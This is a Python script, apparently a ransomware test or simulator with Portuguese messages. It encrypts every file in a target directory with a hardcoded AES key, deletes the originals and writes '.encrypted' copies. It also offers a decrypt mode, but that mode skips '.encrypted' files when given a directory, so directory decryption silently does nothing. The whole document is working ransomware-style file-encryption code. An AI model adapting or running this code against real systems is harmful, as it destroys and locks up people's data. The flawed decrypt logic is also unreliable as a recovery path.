#!/usr/bin/env python3
import os, sys, pyaes, argparse
from pathlib import Path

KEY = b"testeransomwares"
EXT = ".encrypted"

def process_file(path, mode):
    if not os.path.exists(path):
        return f"❌ Não encontrado: {path}"
    
    if mode == "encrypt":
        if path.endswith(EXT):
            return f"⚠️ Já criptografado: {path}"
        with open(path, "rb") as f:
            data = f.read()
        aes = pyaes.AESModeOfOperationCTR(KEY)
        new_data = aes.encrypt(data)
        os.remove(path)
        new_path = path + EXT
        with open(new_path, "wb") as f:
            f.write(new_data)
        return f"🔒 Criptografado: {new_path}"
    
    else:
        if not path.endswith(EXT):
            return f"⚠️ Não é arquivo criptografado: {path}"
        with open(path, "rb") as f:
            data = f.read()
        aes = pyaes.AESModeOfOperationCTR(KEY)
        new_data = aes.decrypt(data)
        os.remove(path)
        new_path = path[:-len(EXT)]
        with open(new_path, "wb") as f:
            f.write(new_data)
        return f"🔓 Descriptografado: {new_path}"

def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--mode", choices=["encrypt", "decrypt"], required=True)
    parser.add_argument("target")
    args = parser.parse_args()
    
    target = os.path.abspath(args.target)
    if os.path.isdir(target):
        count = 0
        for item in os.listdir(target):
            full = os.path.join(target, item)
            if os.path.isfile(full) and not full.endswith(EXT):
                print(process_file(full, args.mode))
                count += 1
        print(f"✅ {count} arquivos processados.")
    else:
        print(process_file(target, args.mode))

if __name__ == "__main__":
    main()
